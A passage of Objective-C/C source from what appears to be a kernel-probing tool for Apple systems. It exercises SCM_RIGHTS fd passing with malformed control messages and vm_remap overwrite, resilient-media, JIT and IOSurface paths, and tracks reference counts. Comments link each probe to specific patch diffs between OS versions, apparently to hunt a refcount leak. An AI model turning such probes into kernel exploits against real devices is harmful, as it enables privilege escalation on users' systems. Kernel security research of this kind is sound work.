            close(cyc[0]);
            close(cyc[1]);
        }
        // Unread multi-fd SCM_RIGHTS batch closed on receiver side (fg_removeuipc / sorflush path)
        int batchSp[2] = { -1, -1 };
        int batchRc = socketpair(AF_UNIX, SOCK_STREAM, 0, batchSp);
        ssize_t sentBatch = -1;
        if (batchRc == 0) {
            int fds[4] = { -1, -1, -1, -1 };
            int pA[2] = { -1, -1 }, pB[2] = { -1, -1 };
            pipe(pA);
            pipe(pB);
            fds[0] = (pA[0] >= 0) ? pA[0] : batchSp[0];
            fds[1] = (pA[1] >= 0) ? pA[1] : batchSp[0];
            fds[2] = (pB[0] >= 0) ? pB[0] : batchSp[1];
            fds[3] = (pB[1] >= 0) ? pB[1] : batchSp[1];
            uint8_t cbufB[CMSG_SPACE(sizeof(int) * 4)];
            memset(cbufB, 0, sizeof(cbufB));
            char dataB = 'B';
            struct iovec iovB = { .iov_base = &dataB, .iov_len = 1 };
            struct msghdr msgB;
            memset(&msgB, 0, sizeof(msgB));
            msgB.msg_iov = &iovB;
            msgB.msg_iovlen = 1;
            msgB.msg_control = cbufB;
            msgB.msg_controllen = CMSG_SPACE(sizeof(int) * 4);
            struct cmsghdr *cmB = CMSG_FIRSTHDR(&msgB);
            cmB->cmsg_level = SOL_SOCKET;
            cmB->cmsg_type = SCM_RIGHTS;
            cmB->cmsg_len = CMSG_LEN(sizeof(int) * 4);
            memcpy(CMSG_DATA(cmB), fds, sizeof(int) * 4);
            sentBatch = sendmsg(batchSp[0], &msgB, 0);
            if (pA[0] >= 0) close(pA[0]);
            if (pA[1] >= 0) close(pA[1]);
            if (pB[0] >= 0) close(pB[0]);
            if (pB[1] >= 0) close(pB[1]);

            // Non-SCM_RIGHTS cmsghdr variants (uipc_send old#12342 diff in 27.2)
            uint8_t cbufBadT[CMSG_SPACE(sizeof(int))];
            memset(cbufBadT, 0, sizeof(cbufBadT));
            struct cmsghdr *cmBadT = (struct cmsghdr *)cbufBadT;
            cmBadT->cmsg_level = SOL_SOCKET;
            cmBadT->cmsg_type = 2;
            cmBadT->cmsg_len = CMSG_LEN(sizeof(int));
            struct msghdr msgBadT;
            memset(&msgBadT, 0, sizeof(msgBadT));
            msgBadT.msg_iov = &iovB;
            msgBadT.msg_iovlen = 1;
            msgBadT.msg_control = cbufBadT;
            msgBadT.msg_controllen = sizeof(cbufBadT);
            errno = 0;
            ssize_t badTypeRc = sendmsg(batchSp[0], &msgBadT, 0);
            int badTypeErr = (badTypeRc >= 0) ? 0 : errno;

            cmBadT->cmsg_level = 0;
            cmBadT->cmsg_type = SCM_RIGHTS;
            errno = 0;
            ssize_t badLvlRc = sendmsg(batchSp[0], &msgBadT, 0);
            int badLvlErr = (badLvlRc >= 0) ? 0 : errno;

            int fionAvail = -1;
            int fionRc = ioctl(batchSp[1], FIONREAD, &fionAvail);
            uint8_t pCbuf[CMSG_SPACE(sizeof(int) * 4)];
            memset(pCbuf, 0, sizeof(pCbuf));
            char pData = 0;
            struct iovec pIov = { .iov_base = &pData, .iov_len = 1 };
            struct msghdr pMsg;
            memset(&pMsg, 0, sizeof(pMsg));
            pMsg.msg_iov = &pIov;
            pMsg.msg_iovlen = 1;
            pMsg.msg_control = pCbuf;
            pMsg.msg_controllen = sizeof(pCbuf);
            ssize_t peekRc = recvmsg(batchSp[1], &pMsg, MSG_PEEK);
            int peekFds = 0;
            struct cmsghdr *pCm = CMSG_FIRSTHDR(&pMsg);
            if (pCm && pCm->cmsg_level == SOL_SOCKET && pCm->cmsg_type == SCM_RIGHTS &&
                pCm->cmsg_len >= CMSG_LEN(sizeof(int))) {
                peekFds = (int)((pCm->cmsg_len - CMSG_LEN(0)) / sizeof(int));
                int *pFdArr = (int *)CMSG_DATA(pCm);
                for (int fi = 0; fi < peekFds && fi < 4; fi++) {
                    if (pFdArr[fi] >= 0) close(pFdArr[fi]);
                }
            }
            int shutRc = shutdown(batchSp[1], SHUT_RD);
            errno = 0;
            ssize_t postShutRc = sendmsg(batchSp[0], &msgB, 0);
            int postShutErr = (postShutRc >= 0) ? 0 : errno;

            close(batchSp[0]);
            close(batchSp[1]);
            [report appendFormat:@"  uipc(sp=%d/%d sent1=%zd recv1=%zd rxFd=%d mflg=0x%x | cyc=%d sentCyc=%zd | batch=%d sentB=%zd badT=%zd(%d) badL=%zd(%d) peek=%zd(q=%d,fds=%d,fion=%d:%d) shut=%d->%zd(%d))\n",
             spRc, spErr, sent1, recv1, rxFd, peekFlags, cycRc, sentCyc, batchRc, sentBatch, badTypeRc, badTypeErr, badLvlRc, badLvlErr,
             peekRc, pMsg.msg_flags, peekFds, fionRc, fionAvail, shutRc, postShutRc, postShutErr];
        } else {
            [report appendFormat:@"  uipc(sp=%d/%d sent1=%zd recv1=%zd rxFd=%d mflg=0x%x | cyc=%d sentCyc=%zd | batch=%d sentB=%zd)\n",
             spRc, spErr, sent1, recv1, rxFd, peekFlags, cycRc, sentCyc, batchRc, sentBatch];
        }
    }

    [KPLog.shared setBreadcrumb:@"kernel:phase3c_remap"];
    [report appendString:@"\n--- Phase 3C: vm_remap Flag Boundary Check (27.0.1 vs 27.2) ---\n"];
    {
        vm_size_t vrSz = (vm_size_t)(pagesize ? pagesize : 16384ULL);
        vm_address_t vrSrc = 0;
        kern_return_t vrAlloc = vm_allocate(mach_task_self(), &vrSrc, vrSz, VM_FLAGS_ANYWHERE);
        if (vrAlloc == KERN_SUCCESS && vrSrc) {
            *(volatile uint8_t *)vrSrc = 0x5A;
            vm_protect(mach_task_self(), vrSrc, vrSz, FALSE, VM_PROT_READ | VM_PROT_WRITE);
            const int flagList[6] = {
                VM_FLAGS_ANYWHERE,
                VM_FLAGS_ANYWHERE | 0x20,      /* RESILIENT_CODESIGN */
                VM_FLAGS_ANYWHERE | 0x40,      /* RESILIENT_MEDIA */
                VM_FLAGS_ANYWHERE | 0x100,     /* bit 8 */
                VM_FLAGS_ANYWHERE | 0x4000,    /* OVERWRITE */
                VM_FLAGS_ANYWHERE | 0x100000   /* RETURN_DATA_ADDR */
            };
            const char *flagNames[6] = { "any", "resCS", "resMed", "bit8", "ovw", "retData" };
            NSMutableArray<NSString *> *vrOut = [NSMutableArray array];
            for (int fi = 0; fi < 6; fi++) {
                vm_address_t dst = 0;
                kern_return_t dkr = KERN_SUCCESS;
                if (flagList[fi] & 0x4000) {
                    dkr = vm_allocate(mach_task_self(), &dst, vrSz, VM_FLAGS_ANYWHERE);
                }
                vm_prot_t rc = 0, rm = 0;
                kern_return_t rkr = (dkr == KERN_SUCCESS) ?
                    vm_remap(mach_task_self(), &dst, vrSz, 0, flagList[fi], mach_task_self(), vrSrc, FALSE, &rc, &rm, VM_INHERIT_NONE) : dkr;
                [vrOut addObject:[NSString stringWithFormat:@"%s=0x%x(%x/%x)", flagNames[fi], rkr, rc, rm]];
                if (dst && (rkr == KERN_SUCCESS || (flagList[fi] & 0x4000))) {
                    vm_deallocate(mach_task_self(), dst, vrSz);
                }
            }
            [report appendFormat:@"  vm_remap_flags: [%@]\n", [vrOut componentsJoinedByString:@", "]];

            // Fixed-address OVERWRITE (0x4000 without ANYWHERE) and MAP_JIT -> vm_remap checks (27.0.1 vs 27.2)
            vm_address_t fixedDst = 0;
            kern_return_t fdAlloc = vm_allocate(mach_task_self(), &fixedDst, vrSz, VM_FLAGS_ANYWHERE);
            kern_return_t ovwFixedKr = (kern_return_t)0xdead, ovwResCsKr = (kern_return_t)0xdead;
            vm_prot_t ovwRc = 0, ovwRm = 0, ovw2Rc = 0, ovw2Rm = 0;
            uint8_t ovwByte = 0, ovwSrcPost = 0;
            if (fdAlloc == KERN_SUCCESS && fixedDst) {
                *(volatile uint8_t *)fixedDst = 0x11;
                ovwFixedKr = vm_remap(mach_task_self(), &fixedDst, vrSz, 0, VM_FLAGS_FIXED | 0x4000 /* OVERWRITE */,
                                      mach_task_self(), vrSrc, FALSE, &ovwRc, &ovwRm, VM_INHERIT_NONE);
                if (ovwFixedKr == KERN_SUCCESS) {
                    ovwByte = *(volatile uint8_t *)fixedDst;
                    *(volatile uint8_t *)fixedDst = 0x7E;
                    ovwSrcPost = *(volatile uint8_t *)vrSrc;
                }
                ovwResCsKr = vm_remap(mach_task_self(), &fixedDst, vrSz, 0, VM_FLAGS_FIXED | 0x4020 /* OVERWRITE|RES_CS */,
                                      mach_task_self(), vrSrc, TRUE, &ovw2Rc, &ovw2Rm, VM_INHERIT_NONE);
                vm_deallocate(mach_task_self(), fixedDst, vrSz);
            }

            void *jitPtr = mmap(NULL, vrSz, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_ANON | MAP_PRIVATE | 0x800 /* MAP_JIT */, -1, 0);
            int jitErr = (jitPtr == MAP_FAILED) ? errno : 0;
            kern_return_t jitRemapKr = (kern_return_t)0xdead, jitCopyKr = (kern_return_t)0xdead;
            vm_prot_t jrC = 0, jrM = 0, jcC = 0, jcM = 0;
            if (jitPtr != MAP_FAILED && jitPtr) {
                vm_address_t jDst = 0, jDst2 = 0;
                jitRemapKr = vm_remap(mach_task_self(), &jDst, vrSz, 0, VM_FLAGS_ANYWHERE | 0x20,
                                      mach_task_self(), (vm_address_t)jitPtr, FALSE, &jrC, &jrM, VM_INHERIT_NONE);
                jitCopyKr = vm_remap(mach_task_self(), &jDst2, vrSz, 0, VM_FLAGS_ANYWHERE | 0x20,
                                     mach_task_self(), (vm_address_t)jitPtr, TRUE, &jcC, &jcM, VM_INHERIT_NONE);
                if (jDst && jitRemapKr == KERN_SUCCESS) vm_deallocate(mach_task_self(), jDst, vrSz);
                if (jDst2 && jitCopyKr == KERN_SUCCESS) vm_deallocate(mach_task_self(), jDst2, vrSz);
                munmap(jitPtr, vrSz);
            }

            // Overwrite over IOSurface-mapped region (sm=5 external object)
            NSDictionary *surfOpts = @{
                (id)kIOSurfaceWidth: @64,
                (id)kIOSurfaceHeight: @64,
                (id)kIOSurfaceBytesPerElement: @4,
                (id)kIOSurfaceAllocSize: @(vrSz)
            };
            IOSurfaceRef remSurf = IOSurfaceCreate((__bridge CFDictionaryRef)surfOpts);
            kern_return_t surfOvwKr = (kern_return_t)0xdead;
            vm_prot_t soC = 0, soM = 0;
            uint8_t surfOvwAfter = 0, surfBaseAfter = 0;
            if (remSurf) {
                IOSurfaceLock(remSurf, 0, NULL);
                uint8_t *sb = (uint8_t *)IOSurfaceGetBaseAddress(remSurf);
                if (sb) *sb = 0x33;
                IOSurfaceUnlock(remSurf, 0, NULL);
                vm_address_t surfMapDst = 0;
                vm_prot_t smC = 0, smM = 0;
                kern_return_t smKr = vm_remap(mach_task_self(), &surfMapDst, vrSz, 0, VM_FLAGS_ANYWHERE,
                                              mach_task_self(), (vm_address_t)sb, FALSE, &smC, &smM, VM_INHERIT_NONE);
                if (smKr == KERN_SUCCESS && surfMapDst) {
                    surfOvwKr = vm_remap(mach_task_self(), &surfMapDst, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                         mach_task_self(), vrSrc, FALSE, &soC, &soM, VM_INHERIT_NONE);
                    if (surfOvwKr == KERN_SUCCESS) {
                        *(volatile uint8_t *)surfMapDst = 0x99;
                        surfOvwAfter = *(volatile uint8_t *)surfMapDst;
                        IOSurfaceLock(remSurf, kIOSurfaceLockReadOnly, NULL);
                        surfBaseAfter = sb ? *sb : 0;
                        IOSurfaceUnlock(remSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    vm_deallocate(mach_task_self(), surfMapDst, vrSz);
                }
                CFRelease(remSurf);
            }
            [report appendFormat:@"  vm_remap_ovw_jit: fixed=(0x%x:%x/%x,b=0x%02x->0x%02x,rcs=0x%x:%x/%x) jit=(%p,e=%d,sh=0x%x:%x/%x,cp=0x%x:%x/%x) surfOvw=(0x%x:%x/%x,m=0x%02x,sb=0x%02x)\n",
             ovwFixedKr, ovwRc, ovwRm, ovwByte, ovwSrcPost, ovwResCsKr, ovw2Rc, ovw2Rm,
             jitPtr, jitErr, jitRemapKr, jrC, jrM, jitCopyKr, jcC, jcM,
             surfOvwKr, soC, soM, surfOvwAfter, surfBaseAfter];

            // RO/RW overwrite protection check + ubc_msync (MS_INVALIDATE | MS_SYNC) boundary check
            vm_address_t roSrc = 0, rwDst = 0;
            kern_return_t roOvwKr = (kern_return_t)0xdead;
            vm_prot_t roC = 0, roM = 0;
            if (vm_allocate(mach_task_self(), &roSrc, vrSz, VM_FLAGS_ANYWHERE) == KERN_SUCCESS &&
                vm_allocate(mach_task_self(), &rwDst, vrSz, VM_FLAGS_ANYWHERE) == KERN_SUCCESS) {
                *(volatile uint8_t *)roSrc = 0x24;
                vm_protect(mach_task_self(), roSrc, vrSz, FALSE, VM_PROT_READ);
                *(volatile uint8_t *)rwDst = 0x12;
                roOvwKr = vm_remap(mach_task_self(), &rwDst, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                   mach_task_self(), roSrc, FALSE, &roC, &roM, VM_INHERIT_NONE);
            }
            if (roSrc) vm_deallocate(mach_task_self(), roSrc, vrSz);
            if (rwDst) vm_deallocate(mach_task_self(), rwDst, vrSz);

            NSString *msPath = [NSTemporaryDirectory() stringByAppendingPathComponent:@"kp5_msync_probe.bin"];
            int mfd = open(msPath.fileSystemRepresentation, O_CREAT | O_RDWR | O_TRUNC, 0600);
            int msSyncRc = -1, msSyncErr = 0, msInvRc = -1, msInvErr = 0, msBadRc = -1, msBadErr = 0;
            if (mfd >= 0) {
                ftruncate(mfd, (off_t)vrSz);
                void *mptr = mmap(NULL, vrSz, PROT_READ | PROT_WRITE, MAP_SHARED, mfd, 0);
                if (mptr != MAP_FAILED && mptr) {
                    *(volatile uint8_t *)mptr = 0xA5;
                    errno = 0;
                    msSyncRc = msync(mptr, vrSz, MS_SYNC);
                    msSyncErr = (msSyncRc == 0) ? 0 : errno;
                    errno = 0;
                    msInvRc = msync(mptr, vrSz, MS_SYNC | MS_INVALIDATE);
                    msInvErr = (msInvRc == 0) ? 0 : errno;
                    errno = 0;
                    msBadRc = msync(mptr, (size_t)0xfffffffffffff000ULL, MS_SYNC | MS_INVALIDATE);
                    msBadErr = (msBadRc == 0) ? 0 : errno;
                    munmap(mptr, vrSz);
                }
                close(mfd);
                unlink(msPath.fileSystemRepresentation);
            }
            [report appendFormat:@"  vm_ro_msync: roOvw=0x%x(%x/%x) msync=[sync=%d(%d),inv=%d(%d),huge=%d(%d)]\n",
             roOvwKr, roC, roM, msSyncRc, msSyncErr, msInvRc, msInvErr, msBadRc, msBadErr];

            // Multi-page VM_FLAGS_OVERWRITE failure path (vm_map_remap old#2990 sp+0x70 cleanup diff in 27.2)
            vm_address_t ovSrc2 = 0, ovDst2 = 0;
            kern_return_t ovFailKr = (kern_return_t)0xdead;
            kern_return_t ovRegKr = (kern_return_t)0xdead;
            vm_prot_t ovC2 = 0, ovM2 = 0;
            uint32_t ovSm = 0, ovRef = 0;
            vm_size_t ovRegSz = 0;
            if (vm_allocate(mach_task_self(), &ovSrc2, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS &&
                vm_allocate(mach_task_self(), &ovDst2, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS) {
                *(volatile uint8_t *)ovSrc2 = 0x6A;
                *(volatile uint8_t *)(ovSrc2 + vrSz) = 0x6B;
                *(volatile uint8_t *)ovDst2 = 0x7A;
                // Seal page 1 of src to VM_PROT_READ only, request VM_PROT_NONE->RW or deallocate page 1 of dst to trigger mid-overwrite error
                vm_deallocate(mach_task_self(), ovDst2 + vrSz, vrSz);
                ovFailKr = vm_remap(mach_task_self(), &ovDst2, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                    mach_task_self(), ovSrc2, FALSE, &ovC2, &ovM2, VM_INHERIT_NONE);
                vm_address_t rAddr = ovDst2;
                vm_region_basic_info_data_64_t rInfo;
                mach_msg_type_number_t rCnt = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t rObj = MACH_PORT_NULL;
                ovRegKr = vm_region_64(mach_task_self(), &rAddr, &ovRegSz, VM_REGION_BASIC_INFO_64,
                                       (vm_region_info_t)&rInfo, &rCnt, &rObj);
                if (ovRegKr == KERN_SUCCESS) {
                    ovSm = rInfo.shared;
                    ovRef = rInfo.reserved;
                    if (rObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), rObj);
                }
            }
            if (ovSrc2) vm_deallocate(mach_task_self(), ovSrc2, vrSz * 2);
            if (ovDst2) vm_deallocate(mach_task_self(), ovDst2, vrSz);
            [report appendFormat:@"  vm_remap_ovw_fail: kr=0x%x(%x/%x) reg=(0x%x,sz=0x%lx,sh=%u,res=%u)\n",
             ovFailKr, ovC2, ovM2, ovRegKr, (unsigned long)ovRegSz, ovSm, ovRef];

            // Targeted mid-overwrite failure paths in vm_map_remap (old#2990 sp+0x70 cleanup diff)
            vm_address_t wSrc = 0, wDst = 0;
            kern_return_t wKr = (kern_return_t)0xdead, wRegKr = (kern_return_t)0xdead;
            int wMlock = -1;
            vm_prot_t wC = 0, wM = 0;
            if (vm_allocate(mach_task_self(), &wSrc, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS &&
                vm_allocate(mach_task_self(), &wDst, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS) {
                *(volatile uint8_t *)wSrc = 0x41;
                *(volatile uint8_t *)(wSrc + vrSz) = 0x42;
                *(volatile uint8_t *)wDst = 0x51;
                *(volatile uint8_t *)(wDst + vrSz) = 0x52;
                wMlock = mlock((void *)(wDst + vrSz), vrSz);
                wKr = vm_remap(mach_task_self(), &wDst, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                               mach_task_self(), wSrc, FALSE, &wC, &wM, VM_INHERIT_NONE);
                vm_address_t wqa = wDst;
                vm_size_t wqs = 0;
                vm_region_basic_info_data_64_t wqi;
                mach_msg_type_number_t wqc = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t wqo = MACH_PORT_NULL;
                wRegKr = vm_region_64(mach_task_self(), &wqa, &wqs, VM_REGION_BASIC_INFO_64,
                                      (vm_region_info_t)&wqi, &wqc, &wqo);
                if (wqo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), wqo);
                if (wMlock == 0) munlock((void *)(wDst + vrSz), vrSz);
            }
            if (wSrc) vm_deallocate(mach_task_self(), wSrc, vrSz * 2);
            if (wDst) vm_deallocate(mach_task_self(), wDst, vrSz * 2);

            // Split-protection 2-page source with VM_PROT_NONE on page 1 + IOSurface overwrite
            vm_address_t spSrc = 0, spDst = 0;
            kern_return_t spOvwKr = (kern_return_t)0xdead, spRcsKr = (kern_return_t)0xdead;
            vm_prot_t spC = 0, spM = 0, spC2 = 0, spM2 = 0;
            uint8_t spDstByte = 0;
            if (vm_allocate(mach_task_self(), &spSrc, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS &&
                vm_allocate(mach_task_self(), &spDst, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS) {
                *(volatile uint8_t *)spSrc = 0x61;
                *(volatile uint8_t *)spDst = 0x71;
                *(volatile uint8_t *)(spDst + vrSz) = 0x72;
                vm_protect(mach_task_self(), spSrc + vrSz, vrSz, FALSE, VM_PROT_NONE);
                spOvwKr = vm_remap(mach_task_self(), &spDst, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                   mach_task_self(), spSrc, FALSE, &spC, &spM, VM_INHERIT_NONE);
                spRcsKr = vm_remap(mach_task_self(), &spDst, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4020,
                                   mach_task_self(), spSrc, FALSE, &spC2, &spM2, VM_INHERIT_NONE);
                vm_address_t sqa = spDst;
                vm_size_t sqs = 0;
                vm_region_basic_info_data_64_t sqi;
                mach_msg_type_number_t sqc = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t sqo = MACH_PORT_NULL;
                if (vm_region_64(mach_task_self(), &sqa, &sqs, VM_REGION_BASIC_INFO_64,
                                 (vm_region_info_t)&sqi, &sqc, &sqo) == KERN_SUCCESS) {
                    if (sqo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), sqo);
                    if (sqi.protection & VM_PROT_READ) spDstByte = *(volatile uint8_t *)spDst;
                }
            }
            if (spSrc) vm_deallocate(mach_task_self(), spSrc, vrSz * 2);
            if (spDst) vm_deallocate(mach_task_self(), spDst, vrSz * 2);
            [report appendFormat:@"  vm_remap_ovw_cases: wired=(ml=%d,kr=0x%x:%x/%x,reg=0x%x) splitNone=(kr=0x%x:%x/%x,rcs=0x%x:%x/%x,b=0x%02x)\n",
             wMlock, wKr, wC, wM, wRegKr, spOvwKr, spC, spM, spRcsKr, spC2, spM2, spDstByte];

            // Probe VM_FLAGS_RESILIENT_MEDIA (0x40) + fault + VM_FLAGS_OVERWRITE (0x4000) failure path in vm_map_remap (old#2990 sp+0x70 cleanup diff)
            // Also record VM_FLAGS_PERMANENT (0x100000) and RLIMIT_AS baseline responses
            IOSurfaceRef leakSurf = IOSurfaceCreate((__bridge CFDictionaryRef)@{
                (id)kIOSurfaceWidth: @64,
                (id)kIOSurfaceHeight: @128,
                (id)kIOSurfaceBytesPerElement: @4,
                (id)kIOSurfaceAllocSize: @(vrSz * 2)
            });
            kern_return_t permAllocKr = (kern_return_t)0xdead, permOvwKr = (kern_return_t)0xdead, rlimOvwKr = (kern_return_t)0xdead;
            kern_return_t rmMakeKr = (kern_return_t)0xdead, rmOvw1Kr = (kern_return_t)0xdead, rmOvw16Kr = (kern_return_t)0xdead;
            kern_return_t rcsMakeKr = (kern_return_t)0xdead, rcsOvwKr = (kern_return_t)0xdead;
            kern_return_t rcsCpKr = (kern_return_t)0xdead, rcsProtKr = (kern_return_t)0xdead, rcsCpOvwKr = (kern_return_t)0xdead;
            kern_return_t anonOvw1Kr = (kern_return_t)0xdead, anonOvw16Kr = (kern_return_t)0xdead;
            kern_return_t rmSrcKr = (kern_return_t)0xdead, rmSrc40Kr = (kern_return_t)0xdead, f49Kr = (kern_return_t)0xdead;
            kern_return_t rmSrcCpKr = (kern_return_t)0xdead, rmSrc40CpKr = (kern_return_t)0xdead;
            kern_return_t rmBigAllocKr = (kern_return_t)0xdead, rmBigOvwKr = (kern_return_t)0xdead;
            kern_return_t txtOvwKr = (kern_return_t)0xdead, txtCpOvwKr = (kern_return_t)0xdead;
            kern_return_t txtRcsOvwKr = (kern_return_t)0xdead, txtRcsCpKr = (kern_return_t)0xdead;
            kern_return_t mmOvwKr = (kern_return_t)0xdead, mmCpOvwKr = (kern_return_t)0xdead, mmProtKr = (kern_return_t)0xdead, mmRcsOvwKr = (kern_return_t)0xdead;
            uint32_t refPre = 0, refPostPerm = 0, refPostRlim = 0, refRm1 = 0, refRm16 = 0;
            uint32_t rmDstRefPre = 0, rmDstRefPost = 0, rmBigRefPre = 0, rmBigRefMid = 0, rmBigRefPost = 0;
            uint32_t rm40RefPre = 0, rm40RefPost = 0, rmFreshRefPre = 0, rmFreshRefPost = 0;
            uint32_t txtRefBase = 0, txtRefPre = 0, txtRefMid = 0, txtRefPost = 0;
            uint32_t txtCpRefBase = 0, txtCpRefPre = 0, txtCpRefMid = 0, txtCpRefPost = 0;
            uint32_t txtRcsRefBase = 0, txtRcsRefPre = 0, txtRcsRefMid = 0, txtRcsRefPost = 0;
            uint32_t txtRcsCpRefBase = 0, txtRcsCpRefPre = 0, txtRcsCpRefMid = 0, txtRcsCpRefPost = 0;
            uint32_t mmRefBase = 0, mmRefPre = 0, mmRefMid = 0, mmRefPost = 0;
            vm_prot_t txtCurP = 0, txtMaxP = 0;
            int mmErr = 0;
            uint32_t anonRefPre = 0, anonRef1 = 0, anonRef16 = 0;
            int rlimRc = -1, rlimErr = 0;
            if (leakSurf) {
                IOSurfaceLock(leakSurf, 0, NULL);
                void *lBase = IOSurfaceGetBaseAddress(leakSurf);
                if (lBase) memset(lBase, 0x51, vrSz * 2);
                IOSurfaceUnlock(leakSurf, 0, NULL);

                vm_address_t lSrc = 0;
                vm_prot_t lC = 0, lM = 0;
                kern_return_t lMapKr = lBase ?
                    vm_remap(mach_task_self(), &lSrc, vrSz * 2, 0, VM_FLAGS_ANYWHERE,
                             mach_task_self(), (vm_address_t)lBase, FALSE, &lC, &lM, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                if (lMapKr == KERN_SUCCESS && lSrc) {
                    vm_region_extended_info_data_t rei0 = {0};
                    vm_address_t ra0 = lSrc; vm_size_t rs0 = 0;
                    mach_msg_type_number_t rc0 = VM_REGION_EXTENDED_INFO_COUNT;
                    mach_port_t ro0 = MACH_PORT_NULL;
                    if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                        refPre = rei0.ref_count;
                        if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                    }

                    vm_address_t permDst = 0;
                    permAllocKr = vm_allocate(mach_task_self(), &permDst, vrSz, VM_FLAGS_ANYWHERE | 0x100000 /* VM_FLAGS_PERMANENT */);
                    if (permAllocKr == KERN_SUCCESS && permDst) {
                        for (int pi = 0; pi < 5; pi++) {
                            vm_prot_t pC = 0, pM = 0;
                            vm_address_t pTarget = permDst;
                            permOvwKr = vm_remap(mach_task_self(), &pTarget, vrSz, 0, VM_FLAGS_FIXED | 0x4000,
                                                 mach_task_self(), lSrc, FALSE, &pC, &pM, VM_INHERIT_NONE);
                            if (permOvwKr == KERN_SUCCESS) break;
                        }
                        ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                            refPostPerm = rei0.ref_count;
                            if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                        }
                        vm_deallocate(mach_task_self(), permDst, vrSz);
                    }

                    // RESILIENT_MEDIA (0x40, copy=TRUE) from untouched page -> fault -> overwrite with VM_FLAGS_FIXED | 0x4000
                    vm_address_t rmRaw = 0, rmTarget = 0;
                    if (vm_allocate(mach_task_self(), &rmRaw, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && rmRaw) {
                        vm_prot_t rmC = 0, rmM = 0;
                        rmMakeKr = vm_remap(mach_task_self(), &rmTarget, vrSz * 2, 0, VM_FLAGS_ANYWHERE | 0x40 /* RESILIENT_MEDIA */,
                                            mach_task_self(), rmRaw, TRUE, &rmC, &rmM, VM_INHERIT_NONE);
                        if (rmMakeKr == KERN_SUCCESS && rmTarget) {
                            *(volatile uint8_t *)rmTarget = 0x22;
                            *(volatile uint8_t *)(rmTarget + vrSz) = 0x23;
                            for (int rmi = 0; rmi < 16; rmi++) {
                                vm_prot_t oC = 0, oM = 0;
                                vm_address_t oTarget = rmTarget;
                                kern_return_t okr = vm_remap(mach_task_self(), &oTarget, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                             mach_task_self(), lSrc, FALSE, &oC, &oM, VM_INHERIT_NONE);
                                if (rmi == 0) {
                                    rmOvw1Kr = okr;
                                    ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                    if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                        refRm1 = rei0.ref_count;
                                        if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                    }
                                }
                                rmOvw16Kr = okr;
                                if (okr == KERN_SUCCESS) break;
                            }
                            ra0 = lSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                            if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                refRm16 = rei0.ref_count;
                                if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                            }

                            // Repeat RESILIENT_MEDIA overwrite check using an anonymous touched source allocation
                            vm_address_t anonSrc = 0;
                            if (vm_allocate(mach_task_self(), &anonSrc, vrSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && anonSrc) {
                                *(volatile uint8_t *)anonSrc = 0x33;
                                *(volatile uint8_t *)(anonSrc + vrSz) = 0x34;
                                ra0 = anonSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                    anonRefPre = rei0.ref_count;
                                    if (ro0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro0);
                                }
                                for (int ai = 0; ai < 16; ai++) {
                                    vm_prot_t aC = 0, aM = 0;
                                    vm_address_t aTarget = rmTarget;
                                    kern_return_t akr = vm_remap(mach_task_self(), &aTarget, vrSz * 2, 0, VM_FLAGS_FIXED | 0x4000,
                                                                 mach_task_self(), anonSrc, FALSE, &aC, &aM, VM_INHERIT_NONE);
                                    if (ai == 0) {
                                        anonOvw1Kr = akr;
                                        ra0 = anonSrc; rs0 = 0; rc0 = VM_REGION_EXTENDED_INFO_COUNT; ro0 = MACH_PORT_NULL;
                                        if (vm_region_64(mach_task_self(), &ra0, &rs0, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rei0, &rc0, &ro0) == KERN_SUCCESS) {
                                            anonRef1 = rei0.ref_count;
